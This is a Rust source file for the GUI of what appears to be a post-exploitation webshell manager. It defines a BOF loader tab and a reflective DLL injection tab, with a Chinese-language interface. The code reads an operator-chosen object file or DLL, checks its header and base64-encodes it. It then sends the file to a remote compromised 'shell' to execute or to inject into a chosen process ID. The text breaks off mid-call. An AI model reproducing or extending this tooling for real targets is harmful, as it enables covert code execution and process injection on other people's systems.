//! Post-Ex Workbench Tabs: BofLoaderTab, ReflectiveDllTab, MemorySpiderTab, and MemshellInjectorTab.

use std::path::{Path, PathBuf};
use std::time::Instant;

use base64::Engine;
use egui::{
    Align, CornerRadius, FontId, Frame, Id, Key, Layout, Margin, Modifiers, RichText, Sense,
    Stroke, Ui, Vec2,
};
use serde_json::{json, Value};

use crate::backend::{PendingResult, RuntimeKind};
use crate::ui::components::{
    danger_button, danger_primary_button, format_bytes, ghost_button, hline, paint_icon,
    primary_button, secondary_button, status_badge, truncate_middle, underline_tab, BadgeTone,
    CodeLang, IconKind,
};
use crate::ui::state::{DesktopAppState, LogLevel, WorkbenchTab};
use crate::ui::theme::{metrics, semibold_font_for, Palette};
use crate::ui::workbench::common::{
    build_module_params, extract_task_id, numbered_workbench_code_area_with_lang,
    parse_json_object, pretty_json, render_result_area_with_meta, split_two_panes_resizable,
    take_tab_refresh, workbench_toolbar, ResultAreaSpec, SplitPaneSpec,
};

pub fn inspect_coff_header(bytes: &[u8]) -> &'static str {
    if bytes.len() < 2 {
        return "Too small";
    }
    match (bytes[0], bytes[1]) {
        (0x64, 0x86) => "COFF x64 (0x8664)",
        (0x4c, 0x01) => "COFF x86 (0x014c)",
        (0x4d, 0x5a) => "PE/MZ Image",
        _ => "Unknown Object",
    }
}

pub fn inspect_pe_header(bytes: &[u8]) -> &'static str {
    if bytes.len() < 2 {
        return "Too small";
    }
    if bytes[0] != b'M' || bytes[1] != b'Z' {
        return "Not MZ/PE";
    }
    if bytes.len() >= 0x40 {
        let pe_off =
            u32::from_le_bytes([bytes[0x3c], bytes[0x3d], bytes[0x3e], bytes[0x3f]]) as usize;
        if pe_off + 6 <= bytes.len() && &bytes[pe_off..pe_off + 4] == b"PE\0\0" {
            let machine = u16::from_le_bytes([bytes[pe_off + 4], bytes[pe_off + 5]]);
            return match machine {
                0x8664 => "PE64 (x64)",
                0x014c => "PE32 (x86)",
                _ => "PE (Other Arch)",
            };
        }
    }
    "MZ/PE"
}

fn normalize_selected_arch(selected_arch: &str) -> Option<&'static str> {
    let lower = selected_arch.to_ascii_lowercase();
    if lower.contains("x64") || lower.contains("amd64") || lower.contains("64") {
        Some("x64")
    } else if lower.contains("x86") || lower.contains("i386") || lower.contains("32") {
        Some("x86")
    } else {
        None
    }
}

/// Evaluate semantic badge tone and optional target arch switch suggestion for COFF headers.
pub fn coff_inspect_tone(bytes: &[u8], selected_arch: &str) -> (BadgeTone, Option<&'static str>) {
    let detected = match inspect_coff_header(bytes) {
        "COFF x64 (0x8664)" => "x64",
        "COFF x86 (0x014c)" => "x86",
        _ => return (BadgeTone::Danger, None),
    };
    if normalize_selected_arch(selected_arch) == Some(detected) {
        (BadgeTone::Success, None)
    } else {
        (BadgeTone::Warning, Some(detected))
    }
}

/// Evaluate semantic badge tone and optional target arch switch suggestion for PE headers.
pub fn pe_inspect_tone(bytes: &[u8], selected_arch: &str) -> (BadgeTone, Option<&'static str>) {
    let detected = match inspect_pe_header(bytes) {
        "PE64 (x64)" => "x64",
        "PE32 (x86)" => "x86",
        "PE (Other Arch)" | "MZ/PE" => return (BadgeTone::Warning, None),
        _ => return (BadgeTone::Danger, None),
    };
    if normalize_selected_arch(selected_arch) == Some(detected) {
        (BadgeTone::Success, None)
    } else {
        (BadgeTone::Warning, Some(detected))
    }
}

fn take_header_sample(bytes: &[u8]) -> Vec<u8> {
    let mut keep = bytes.len().min(512);
    if bytes.len() >= 0x40 && bytes[0] == b'M' && bytes[1] == b'Z' {
        let pe_off =
            u32::from_le_bytes([bytes[0x3c], bytes[0x3d], bytes[0x3e], bytes[0x3f]]) as usize;
        if let Some(end) = pe_off.checked_add(6) {
            if end <= bytes.len() && end <= 64 * 1024 {
                keep = keep.max(end);
            }
        }
    }
    bytes[..keep].to_vec()
}

fn format_json_in_place(raw: &mut String, err_slot: &mut Option<String>) {
    match parse_json_object(raw) {
        Ok(val) => {
            *raw = pretty_json(&val);
            *err_slot = None;
        }
        Err(e) => {
            *err_slot = Some(e);
        }
    }
}

/// L1 lightweight `×` clear button: `text_muted` at rest, `palette.danger` on hover, no fill.
fn compact_clear_x_button(ui: &mut Ui, palette: &Palette, tip: &str) -> egui::Response {
    let (rect, resp) = ui.allocate_exact_size(Vec2::splat(20.0), Sense::click());
    if ui.is_rect_visible(rect) {
        let fg = if resp.hovered() {
            palette.danger
        } else {
            palette.text_muted
        };
        let galley = ui.fonts(|f| {
            f.layout_no_wrap("×".to_string(), FontId::proportional(metrics::FONT_LG), fg)
        });
        let pos = egui::pos2(
            rect.center().x - galley.size().x * 0.5,
            rect.center().y - galley.size().y * 0.5,
        );
        ui.painter().galley(pos, galley, fg);
    }
    resp.on_hover_text(tip)
}

/// Shared compact file chip + semantic header validation row.
/// Returns `Some("x86" | "x64")` when the user clicks the 1-click architecture switch button.
#[allow(clippy::too_many_arguments)]
fn render_payload_file_row(
    ui: &mut Ui,
    palette: &Palette,
    local_path: &mut String,
    file_size: &mut Option<u64>,
    inspected_header: &mut Option<Vec<u8>>,
    inspect_label: Option<&'static str>,
    inspect_result: Option<(BadgeTone, Option<&'static str>)>,
) -> Option<&'static str> {
    let mut switch_arch: Option<&'static str> = None;

    if !local_path.is_empty() {
        if file_size.is_none() {
            *file_size = std::fs::metadata(&*local_path).ok().map(|m| m.len());
        }
        let full_path = local_path.clone();
        let file_name = Path::new(&full_path)
            .file_name()
            .and_then(|n| n.to_str())
            .unwrap_or(full_path.as_str());
        let max_chars = ((ui.available_width() - 108.0) / 7.5).clamp(10.0, 34.0) as usize;
        let short_name = truncate_middle(file_name, max_chars);

        let mut clear_clicked = false;
        Frame::NONE
            .fill(palette.bg_elevated)
            .stroke(Stroke::new(metrics::STROKE_UI, palette.border))
            .corner_radius(CornerRadius::same(metrics::RADIUS_CTRL))
            .inner_margin(Margin::symmetric(6, 3))
            .show(ui, |ui| {
                let w = ui.available_width();
                if w.is_finite() && w > 0.0 {
                    ui.set_min_width(w);
                }
                ui.horizontal(|ui| {
                    ui.spacing_mut().item_spacing = Vec2::new(6.0, 0.0);
                    paint_icon(ui, IconKind::File, 13.0, palette.accent);
                    ui.label(
                        RichText::new(short_name)
                            .size(metrics::FONT_SM)
                            .color(palette.text_primary),
                    )
                    .on_hover_text(&full_path);
                    if let Some(sz) = *file_size {
                        ui.label(
                            RichText::new(format_bytes(sz))
                                .monospace()
                                .size(metrics::FONT_SM)
                                .color(palette.text_muted),
                        );
                    }
                    ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                        if compact_clear_x_button(ui, palette, "清除已选文件").clicked() {
                            clear_clicked = true;
                        }
                    });
                });
            });

        if clear_clicked {
            local_path.clear();
            *file_size = None;
            *inspected_header = None;
            return None;
        }
    }

    if let (Some(label), Some((tone, mismatch_arch))) = (inspect_label, inspect_result) {
        ui.horizontal_wrapped(|ui| {
            ui.spacing_mut().item_spacing = Vec2::new(6.0, 4.0);
            status_badge(ui, palette, label, tone);
            if let Some(target_arch) = mismatch_arch {
                if secondary_button(ui, palette, &format!("切换为 {target_arch}")).clicked() {
                    switch_arch = Some(target_arch);
                }
            }
        });
    }

    switch_arch
}

fn left_pane_editor_height(ui: &Ui, pane_top: f32, avail_h: f32) -> f32 {
    let used_h = (ui.cursor().top() - pane_top).max(0.0);
    let avail_rem = ui.available_height();
    let remaining = if avail_rem.is_finite() && avail_rem < avail_h {
        avail_rem
    } else {
        avail_h - 16.0 - used_h
    };
    (remaining - 16.0).max(160.0)
}

fn render_native_runtime_warning_strip(
    ui: &mut Ui,
    palette: &Palette,
    runtime: Option<RuntimeKind>,
) {
    let Some(rt) = runtime else {
        return;
    };
    if !matches!(
        rt,
        RuntimeKind::Java | RuntimeKind::Php | RuntimeKind::NodeJs
    ) {
        return;
    }
    let resp = Frame::NONE
        .fill(palette.bg_elevated)
        .inner_margin(Margin {
            left: 12,
            right: 10,
            top: 4,
            bottom: 4,
        })
        .show(ui, |ui| {
            let w = ui.available_width();
            if w.is_finite() && w > 0.0 {
                ui.set_min_width(w);
            }
            ui.horizontal(|ui| {
                ui.spacing_mut().item_spacing.x = 0.0;
                ui.label(
                    RichText::new("提示：")
                        .font(semibold_font_for(ui, metrics::FONT_SM))
                        .color(palette.warning),
                );
                ui.label(
                    RichText::new(format!(
                        "当前目标运行时为 {rt}，该原生后渗透模块通常仅适用于 Windows / Native 目标"
                    ))
                    .size(metrics::FONT_SM)
                    .color(palette.text_primary),
                );
            });
        });
    let r = resp.response.rect;
    let p = ui.painter();
    p.rect_filled(
        egui::Rect::from_min_max(r.min, egui::pos2(r.left() + 3.0, r.bottom())),
        CornerRadius::ZERO,
        palette.warning,
    );
    let bottom_y = r.bottom() - 0.5;
    p.line_segment(
        [
            egui::pos2(r.left(), bottom_y),
            egui::pos2(r.right(), bottom_y),
        ],
        Stroke::new(metrics::STROKE_UI, palette.divider),
    );
}

fn render_left_config_pane(
    ui: &mut Ui,
    palette: &Palette,
    id_salt: (&str, &str),
    avail_h: f32,
    add_contents: impl FnOnce(&mut Ui),
) {
    Frame::NONE
        .fill(palette.bg_surface)
        .inner_margin(Margin::symmetric(10, 8))
        .show(ui, |ui| {
            let w = ui.available_width();
            if w.is_finite() && w > 0.0 {
                ui.set_min_width(w);
            }
            let inner_h = (avail_h - 16.0).max(1.0);
            ui.set_min_height(inner_h);
            egui::ScrollArea::vertical()
                .id_salt(id_salt)
                .max_height(inner_h)
                .auto_shrink([false, false])
                .show(ui, |ui| {
                    ui.spacing_mut().item_spacing = Vec2::new(6.0, 6.0);
                    add_contents(ui);
                });
        });
}

#[allow(clippy::too_many_arguments)]
fn render_right_output_pane(
    ui: &mut Ui,
    palette: &Palette,
    state: &mut DesktopAppState,
    id_salt: &str,
    title: &str,
    loading: bool,
    task_id: Option<&str>,
    elapsed_ms: Option<u64>,
    extra_meta: Option<&str>,
    avail_h: f32,
    output: &mut String,
    error: &mut Option<String>,
) {
    Frame::NONE
        .fill(palette.bg_surface)
        .inner_margin(Margin::ZERO)
        .show(ui, |ui| {
            let w = ui.available_width();
            if w.is_finite() && w > 0.0 {
                ui.set_min_width(w);
            }
            ui.set_min_height(avail_h.max(1.0));
            let reserve = if error.is_some() { 68.0 } else { 30.0 };
            render_result_area_with_meta(
                ui,
                state,
                ResultAreaSpec {
                    id_salt,
                    title,
                    loading,
                    task_id,
                    max_height: (avail_h - reserve).max(120.0),
                },
                elapsed_ms,
                extra_meta,
                output,
                error,
            );
        });
}

// ---------------------------------------------------------------------------
// 1. BofLoaderTab
// ---------------------------------------------------------------------------

struct BofState {
    arch: String,
    local_path: String,
    file_size: Option<u64>,
    inspected_header: Option<Vec<u8>>,
    method: String,
    entry: String,
    args_str: String,
    extra_json: String,
    output: String,
    last_task_id: Option<String>,
    last_elapsed_ms: Option<u64>,
    last_meta: Option<String>,
    error: Option<String>,
    started_at: Option<Instant>,
    pending: Option<PendingResult<Value>>,
}

impl Default for BofState {
    fn default() -> Self {
        Self {
            arch: "bof_x64".to_string(),
            local_path: String::new(),
            file_size: None,
            inspected_header: None,
            method: "execute".to_string(),
            entry: "go".to_string(),
            args_str: String::new(),
            extra_json: "{}".to_string(),
            output: String::new(),
            last_task_id: None,
            last_elapsed_ms: None,
            last_meta: None,
            error: None,
            started_at: None,
            pending: None,
        }
    }
}

pub fn render_bof(ui: &mut Ui, shell_id: &str, state: &mut DesktopAppState) {
    let palette = state.palette();
    let backend = state.backend.clone();
    let _ = take_tab_refresh(state, shell_id, WorkbenchTab::BofLoader);

    let mut run_bof = false;
    let mut do_cancel = false;
    let mut toast_err: Option<String> = None;
    let mut online_ms: Option<u64> = None;
    let mut mark_online = false;

    {
        let st = state.workbench_store.get_or_default::<BofState>(shell_id);
        if let Some(res) = PendingResult::poll_slot(&mut st.pending) {
            let ms = st
                .started_at
                .take()
                .map(|t| (t.elapsed().as_millis() as u64).max(1));
            st.last_elapsed_ms = ms;
            match res {
                Ok(v) => {
                    mark_online = true;
                    if ms.is_some() {
                        online_ms = ms;
                    }
                    st.error = None;
                    st.last_task_id = extract_task_id(&v);
                    st.output = pretty_json(&v);
                }
                Err(e) => {
                    let msg = format!("BOF 执行失败: {e}");
                    st.error = Some(msg.clone());
                    toast_err = Some(msg);
                }
            }
        }
    }

    if mark_online {
        state.mark_shell_online(shell_id, None, online_ms);
    }

    if let Some(err) = toast_err {
        state.toast_error(err.clone());
        state.push_log(LogLevel::Error, format!("[{shell_id}] {err}"));
    }

    let (loading_now, has_file_now) = {
        let st = state.workbench_store.get_or_default::<BofState>(shell_id);
        (
            st.pending.is_some(),
            !st.local_path.trim().is_empty() && st.file_size != Some(0),
        )
    };
    if !loading_now
        && has_file_now
        && ui.input_mut(|i| i.consume_key(Modifiers::COMMAND, Key::Enter))
    {
        run_bof = true;
    }

    workbench_toolbar(ui, &palette, |ui| {
        let st = state.workbench_store.get_or_default::<BofState>(shell_id);
        let loading = st.pending.is_some();
        let has_file = !st.local_path.trim().is_empty() && st.file_size != Some(0);
        ui.horizontal(|ui| {
            if underline_tab(ui, &palette, "bof_x64", st.arch == "bof_x64").clicked() {
                st.arch = "bof_x64".to_string();
            }
            if underline_tab(ui, &palette, "bof_x86", st.arch == "bof_x86").clicked() {
                st.arch = "bof_x86".to_string();
            }
            ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                let run_resp = ui
                    .add_enabled_ui(has_file && !loading, |ui| {
                        primary_button(ui, &palette, "加载并执行 (Ctrl+Enter)")
                    })
                    .inner
                    .on_hover_text(if has_file {
                        "加载并执行 BOF (Ctrl+Enter)"
                    } else {
                        "请先选择本地 .o / .exe 文件"
                    })
                    .on_disabled_hover_text(if !has_file {
                        "请先选择本地 .o / .exe 文件"
                    } else {
                        "正在执行 BOF..."
                    });
                if run_resp.clicked() {
                    run_bof = true;
                }
                if loading {
                    if secondary_button(ui, &palette, "取消").clicked() {
                        do_cancel = true;
                    }
                    ui.spinner();
                }
            });
        });
    });

    if do_cancel {
        let st = state.workbench_store.get_or_default::<BofState>(shell_id);
        st.pending = None;
        st.started_at = None;
        state.toast_info("已取消等待当前 BOF 请求");
    }

    ui.spacing_mut().item_spacing = Vec2::ZERO;
    let shell_runtime = state.find_shell(shell_id).map(|s| s.runtime);
    render_native_runtime_warning_strip(ui, &palette, shell_runtime);
    let split_spec = SplitPaneSpec::new(Id::new(("bof_split", shell_id)), 0.36, 250.0, 260.0);
    split_two_panes_resizable(
        ui,
        &palette,
        split_spec,
        state,
        |ui, state, avail_h| {
            render_left_config_pane(ui, &palette, ("bof_cfg_scroll", shell_id), avail_h, |ui| {
                let pane_top = ui.cursor().top();
                let st = state.workbench_store.get_or_default::<BofState>(shell_id);
                ui.horizontal(|ui| {
                    if secondary_button(ui, &palette, "选择本地 .o 文件").clicked() {
                        if let Some(p) = rfd::FileDialog::new()
                            .add_filter("COFF BOF", &["o", "obj", "bin"])
                            .pick_file()
                        {
                            match std::fs::read(&p) {
                                Ok(bytes) => {
                                    st.file_size = Some(bytes.len() as u64);
                                    let hdr = take_header_sample(&bytes);
                                    if let (_, Some(detected_arch)) =
                                        coff_inspect_tone(&hdr, &st.arch)
                                    {
                                        st.arch = if detected_arch == "x86" {
                                            "bof_x86".to_string()
                                        } else {
                                            "bof_x64".to_string()
                                        };
                                    }
                                    st.inspected_header = Some(hdr);
                                    st.error = None;
                                }
                                Err(e) => {
                                    st.file_size = std::fs::metadata(&p).ok().map(|m| m.len());
                                    st.inspected_header = None;
                                    st.error = Some(format!("读取失败: {e}"));
                                }
                            }
                            st.local_path = p.display().to_string();
                        }
                    }
                    if ui
                        .add_enabled_ui(!st.local_path.is_empty(), |ui| {
                            secondary_button(ui, &palette, "校验魔数")
                        })
                        .inner
                        .clicked()
                    {
                        let p = PathBuf::from(&st.local_path);
                        match std::fs::read(&p) {
                            Ok(bytes) => {
                                st.file_size = Some(bytes.len() as u64);
                                st.inspected_header = Some(take_header_sample(&bytes));
                                st.error = None;
                            }
                            Err(e) => st.error = Some(format!("读取失败: {e}")),
                        }
                    }
                    if st.local_path.trim().is_empty() {
                        ui.label(
                            RichText::new("未选择文件")
                                .size(metrics::FONT_SM)
                                .color(palette.text_muted),
                        );
                    }
                });

                let (inspect_label, inspect_result) = st
                    .inspected_header
                    .as_deref()
                    .map(|hdr| {
                        (
                            Some(inspect_coff_header(hdr)),
                            Some(coff_inspect_tone(hdr, &st.arch)),
                        )
                    })
                    .unwrap_or((None, None));
                if let Some(target_arch) = render_payload_file_row(
                    ui,
                    &palette,
                    &mut st.local_path,
                    &mut st.file_size,
                    &mut st.inspected_header,
                    inspect_label,
                    inspect_result,
                ) {
                    st.arch = if target_arch == "x86" {
                        "bof_x86".to_string()
                    } else {
                        "bof_x64".to_string()
                    };
                }

                hline(ui, &palette);
                let input_w = (ui.available_width() - 96.0).clamp(110.0, 300.0);
                egui::Grid::new(("bof_grid", shell_id))
                    .num_columns(2)
                    .striped(false)
                    .min_col_width(76.0)
                    .spacing([8.0, 6.0])
                    .show(ui, |ui| {
                        ui.label(
                            RichText::new("调用方法:")
                                .size(metrics::FONT_SM)
                                .color(palette.text_muted),
                        );
                        ui.add(
                            egui::TextEdit::singleline(&mut st.method)
                                .font(egui::TextStyle::Monospace)
                                .desired_width(input_w)
                                .vertical_align(Align::Center),
                        );
                        ui.end_row();
                        ui.label(
                            RichText::new("入口函数:")
                                .size(metrics::FONT_SM)
                                .color(palette.text_muted),
                        );
                        ui.add(
                            egui::TextEdit::singleline(&mut st.entry)
                                .font(egui::TextStyle::Monospace)
                                .desired_width(input_w)
                                .vertical_align(Align::Center),
                        );
                        ui.end_row();
                        ui.label(
                            RichText::new("参数串:")
                                .size(metrics::FONT_SM)
                                .color(palette.text_muted),
                        );
                        ui.add(
                            egui::TextEdit::singleline(&mut st.args_str)
                                .font(egui::TextStyle::Monospace)
                                .desired_width(input_w)
                                .vertical_align(Align::Center)
                                .hint_text("可选命令行/参数串"),
                        );
                        ui.end_row();
                    });

                ui.horizontal(|ui| {
                    ui.label(
                        RichText::new("扩展 JSON 参数:")
                            .size(metrics::FONT_SM)
                            .color(palette.text_muted),
                    );
                    ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                        if ghost_button(ui, &palette, "JSON 格式化", false).clicked() {
                            format_json_in_place(&mut st.extra_json, &mut st.error);
                        }
                    });
                });
                let editor_h = left_pane_editor_height(ui, pane_top, avail_h);
                let json_id = format!("bof_extra_{shell_id}");
                numbered_workbench_code_area_with_lang(
                    ui,
                    &palette,
                    &json_id,
                    &mut st.extra_json,
                    CodeLang::Json,
                    true,
                    editor_h,
                );
            });
        },
        |ui, state, avail_h| {
            let (mut out, mut err, loading, tid, elapsed_ms, meta) = {
                let st = state.workbench_store.get_or_default::<BofState>(shell_id);
                (
                    std::mem::take(&mut st.output),
                    st.error.take(),
                    st.pending.is_some(),
                    st.last_task_id.clone(),
                    st.last_elapsed_ms,
                    st.last_meta.clone(),
                )
            };
            let id_salt = format!("bof_out_{shell_id}");
            render_right_output_pane(
                ui,
                &palette,
                state,
                &id_salt,
                "BOF 执行输出",
                loading,
                tid.as_deref(),
                elapsed_ms,
                meta.as_deref(),
                avail_h,
                &mut out,
                &mut err,
            );
            let st = state.workbench_store.get_or_default::<BofState>(shell_id);
            st.output = out;
            st.error = err;
        },
    );

    if run_bof {
        let st = state.workbench_store.get_or_default::<BofState>(shell_id);
        let path = if !st.local_path.is_empty() {
            Some(PathBuf::from(&st.local_path))
        } else {
            None
        };
        match (path, parse_json_object(&st.extra_json)) {
            (Some(p), Ok(Value::Object(mut extra_map))) => match std::fs::read(&p) {
                Ok(bytes) => {
                    st.file_size = Some(bytes.len() as u64);
                    st.inspected_header = Some(take_header_sample(&bytes));
                    let b64 = base64::engine::general_purpose::STANDARD.encode(&bytes);
                    extra_map.insert("bofBytes".into(), Value::String(b64.clone()));
                    extra_map.insert("bytes".into(), Value::String(b64));
                    extra_map.insert("entry".into(), Value::String(st.entry.trim().to_string()));
                    if !st.args_str.trim().is_empty() {
                        extra_map
                            .insert("args".into(), Value::String(st.args_str.trim().to_string()));
                    }
                    st.error = None;
                    st.last_meta = Some(format!("{} · {}", st.arch, st.entry.trim()));
                    st.started_at = Some(Instant::now());
                    st.pending = Some(backend.invoke_module(
                        shell_id,
                        st.arch.clone(),
                        build_module_params(&st.method, Value::Object(extra_map)),
                    ));
                }
                Err(e) => st.error = Some(format!("读取 BOF 文件失败: {e}")),
            },
            (None, _) => st.error = Some("请选择本地 .o / .obj 文件".to_string()),
            (_, Err(e)) => st.error = Some(e),
            _ => {}
        }
    }
}

// ---------------------------------------------------------------------------
// 2. ReflectiveDllTab
// ---------------------------------------------------------------------------

struct ReflectiveDllState {
    arch: String,
    local_path: String,
    file_size: Option<u64>,
    inspected_header: Option<Vec<u8>>,
    method: String,
    pid: u32,
    export_fn: String,
    args_str: String,
    output: String,
    last_task_id: Option<String>,
    last_elapsed_ms: Option<u64>,
    last_meta: Option<String>,
    error: Option<String>,
    started_at: Option<Instant>,
    pending: Option<PendingResult<Value>>,
}

impl Default for ReflectiveDllState {
    fn default() -> Self {
        Self {
            arch: "reflective_dll_x64".to_string(),
            local_path: String::new(),
            file_size: None,
            inspected_header: None,
            method: "inject".to_string(),
            pid: 0,
            export_fn: "ReflectiveLoader".to_string(),
            args_str: String::new(),
            output: String::new(),
            last_task_id: None,
            last_elapsed_ms: None,
            last_meta: None,
            error: None,
            started_at: None,
            pending: None,
        }
    }
}

pub fn render_reflective_dll(ui: &mut Ui, shell_id: &str, state: &mut DesktopAppState) {
    let palette = state.palette();
    let backend = state.backend.clone();
    let _ = take_tab_refresh(state, shell_id, WorkbenchTab::ReflectiveDll);

    let mut do_inject = false;
    let mut do_cancel = false;
    let mut toast_err: Option<String> = None;
    let mut online_ms: Option<u64> = None;
    let mut mark_online = false;

    {
        let st = state
            .workbench_store
            .get_or_default::<ReflectiveDllState>(shell_id);
        if let Some(res) = PendingResult::poll_slot(&mut st.pending) {
            let ms = st
                .started_at
                .take()
                .map(|t| (t.elapsed().as_millis() as u64).max(1));
            st.last_elapsed_ms = ms;
            match res {
                Ok(v) => {
                    mark_online = true;
                    if ms.is_some() {
                        online_ms = ms;
                    }
                    st.error = None;
                    st.last_task_id = extract_task_id(&v);
                    st.output = pretty_json(&v);
                }
                Err(e) => {
                    let msg = format!("反射 DLL 注入失败: {e}");
                    st.error = Some(msg.clone());
                    toast_err = Some(msg);
                }
            }
        }
    }

    if mark_online {
        state.mark_shell_online(shell_id, None, online_ms);
    }

    if let Some(err) = toast_err {
        state.toast_error(err.clone());
        state.push_log(LogLevel::Error, format!("[{shell_id}] {err}"));
    }

    let (loading_now, has_file_now) = {
        let st = state
            .workbench_store
            .get_or_default::<ReflectiveDllState>(shell_id);
        (
            st.pending.is_some(),
            !st.local_path.trim().is_empty() && st.file_size != Some(0),
        )
    };
    if !loading_now
        && has_file_now
        && ui.input_mut(|i| i.consume_key(Modifiers::COMMAND, Key::Enter))
    {
        do_inject = true;
    }

    workbench_toolbar(ui, &palette, |ui| {
        let st = state
            .workbench_store
            .get_or_default::<ReflectiveDllState>(shell_id);
        let loading = st.pending.is_some();
        let has_file = !st.local_path.trim().is_empty() && st.file_size != Some(0);
        ui.horizontal(|ui| {
            if underline_tab(
                ui,
                &palette,
                "reflective_dll_x64",
                st.arch == "reflective_dll_x64",
            )
            .clicked()
            {
                st.arch = "reflective_dll_x64".to_string();
            }
            if underline_tab(
                ui,
                &palette,
                "reflective_dll_x86",
                st.arch == "reflective_dll_x86",
            )
            .clicked()
            {
                st.arch = "reflective_dll_x86".to_string();
            }
            ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                let inject_resp = ui
                    .add_enabled_ui(has_file && !loading, |ui| {
                        primary_button(ui, &palette, "注入 / 执行 (Ctrl+Enter)")
                    })
                    .inner
                    .on_hover_text(if has_file {
                        "注入并执行 DLL (Ctrl+Enter)"
                    } else {
                        "请先选择本地 .o / .exe 文件"
                    })
                    .on_disabled_hover_text(if !has_file {
                        "请先选择本地 .o / .exe 文件"
                    } else {
                        "正在执行反射 DLL 注入..."
                    });
                if inject_resp.clicked() {
                    do_inject = true;
                }
                if loading {
                    if secondary_button(ui, &palette, "取消").clicked() {
                        do_cancel = true;
                    }
                    ui.spinner();
                }
            });
        });
    });

    if do_cancel {
        let st = state
            .workbench_store
            .get_or_default::<ReflectiveDllState>(shell_id);
        st.pending = None;
        st.started_at = None;
        state.toast_info("已取消等待当前反射 DLL 请求");
    }

    ui.spacing_mut().item_spacing = Vec2::ZERO;
    let shell_runtime = state.find_shell(shell_id).map(|s| s.runtime);
    render_native_runtime_warning_strip(ui, &palette, shell_runtime);
    let split_spec = SplitPaneSpec::new(Id::new(("rdll_split", shell_id)), 0.36, 250.0, 260.0);
    split_two_panes_resizable(
        ui,
        &palette,
        split_spec,
        state,
        |ui, state, avail_h| {
            render_left_config_pane(ui, &palette, ("rdll_cfg_scroll", shell_id), avail_h, |ui| {
                let pane_top = ui.cursor().top();
                let st = state
                    .workbench_store
                    .get_or_default::<ReflectiveDllState>(shell_id);
                ui.horizontal(|ui| {
                    if secondary_button(ui, &palette, "选择本地 .dll 文件").clicked() {
                        if let Some(p) = rfd::FileDialog::new()
                            .add_filter("DLL", &["dll", "bin"])
                            .pick_file()
                        {
                            match std::fs::read(&p) {
                                Ok(bytes) => {
                                    st.file_size = Some(bytes.len() as u64);
                                    st.inspected_header = Some(take_header_sample(&bytes));
                                    st.error = None;
                                }
                                Err(e) => {
                                    st.file_size = std::fs::metadata(&p).ok().map(|m| m.len());
                                    st.inspected_header = None;
                                    st.error = Some(format!("读取失败: {e}"));
                                }
                            }
                            st.local_path = p.display().to_string();
                        }
                    }
                    if ui
                        .add_enabled_ui(!st.local_path.is_empty(), |ui| {
                            secondary_button(ui, &palette, "校验魔数")
                        })
                        .inner
                        .clicked()
                    {
                        let p = PathBuf::from(&st.local_path);
                        match std::fs::read(&p) {
                            Ok(bytes) => {
                                st.file_size = Some(bytes.len() as u64);
                                st.inspected_header = Some(take_header_sample(&bytes));
                                st.error = None;
                            }
                            Err(e) => st.error = Some(format!("读取失败: {e}")),
                        }
                    }
                    if st.local_path.trim().is_empty() {
                        ui.label(
                            RichText::new("未选择文件")
                                .size(metrics::FONT_SM)
                                .color(palette.text_muted),
                        );
                    }
                });

                let (inspect_label, inspect_result) = st
                    .inspected_header
                    .as_deref()
                    .map(|hdr| {
                        (
                            Some(inspect_pe_header(hdr)),
                            Some(pe_inspect_tone(hdr, &st.arch)),
                        )
                    })
                    .unwrap_or((None, None));
                if let Some(target_arch) = render_payload_file_row(
                    ui,
                    &palette,
                    &mut st.local_path,
                    &mut st.file_size,
                    &mut st.inspected_header,
                    inspect_label,
                    inspect_result,
                ) {
                    st.arch = if target_arch == "x86" {
                        "reflective_dll_x86".to_string()
                    } else {
                        "reflective_dll_x64".to_string()
                    };
                }

                hline(ui, &palette);
                let input_w = (ui.available_width() - 120.0).clamp(110.0, 280.0);
                egui::Grid::new(("rdll_grid", shell_id))
                    .num_columns(2)
                    .striped(false)
                    .min_col_width(102.0)
                    .spacing([8.0, 6.0])
                    .show(ui, |ui| {
                        ui.label(
                            RichText::new("调用方法:")
                                .size(metrics::FONT_SM)
                                .color(palette.text_muted),
                        );
                        ui.add(
                            egui::TextEdit::singleline(&mut st.method)
                                .font(egui::TextStyle::Monospace)
                                .desired_width(input_w)
                                .vertical_align(Align::Center),
                        );
                        ui.end_row();
                        ui.label(
                            RichText::new("目标 PID (0=当前):")
                                .size(metrics::FONT_SM)
                                .color(palette.text_muted),
                        );
                        ui.add(egui::DragValue::new(&mut st.pid).range(0..=u32::MAX));
                        ui.end_row();
                        ui.label(
                            RichText::new("导出函数:")
                                .size(metrics::FONT_SM)
                                .color(palette.text_muted),
                        );
                        ui.add(
                            egui::TextEdit::singleline(&mut st.export_fn)
                                .font(egui::TextStyle::Monospace)
                                .desired_width(input_w)
                                .vertical_align(Align::Center),
                        );
                        ui.end_row();
                    });
                ui.label(
                    RichText::new("命令参数:")
                        .size(metrics::FONT_SM)
                        .color(palette.text_muted),
                );
                let editor_h = left_pane_editor_height(ui, pane_top, avail_h);
                let args_id = format!("rdll_args_{shell_id}");
                numbered_workbench_code_area_with_lang(
                    ui,
                    &palette,
                    &args_id,
                    &mut st.args_str,
                    CodeLang::Plain,
                    true,
                    editor_h,
                );
            });
        },
        |ui, state, avail_h| {
            let (mut out, mut err, loading, tid, elapsed_ms, meta) = {
                let st = state
                    .workbench_store
                    .get_or_default::<ReflectiveDllState>(shell_id);
                (
                    std::mem::take(&mut st.output),
                    st.error.take(),
                    st.pending.is_some(),
                    st.last_task_id.clone(),
                    st.last_elapsed_ms,
                    st.last_meta.clone(),
                )
            };
            let id_salt = format!("rdll_out_{shell_id}");
            render_right_output_pane(
                ui,
                &palette,
                state,
                &id_salt,
                "执行输出",
                loading,
                tid.as_deref(),
                elapsed_ms,
                meta.as_deref(),
                avail_h,
                &mut out,
                &mut err,
            );
            let st = state
                .workbench_store
                .get_or_default::<ReflectiveDllState>(shell_id);
            st.output = out;
            st.error = err;
        },
    );

    if do_inject {
        let st = state
            .workbench_store
            .get_or_default::<ReflectiveDllState>(shell_id);
        let path = if !st.local_path.is_empty() {
            Some(PathBuf::from(&st.local_path))
        } else {
            None
        };
        match path {
            Some(p) => match std::fs::read(&p) {
                Ok(bytes) => {
                    st.file_size = Some(bytes.len() as u64);
                    st.inspected_header = Some(take_header_sample(&bytes));
                    let b64 = base64::engine::general_purpose::STANDARD.encode(&bytes);
                    st.error = None;
                    st.last_meta = Some(format!("{} · pid={}", st.arch, st.pid));
                    st.started_at = Some(Instant::now());
                    st.pending = Some(backend.invoke_module(
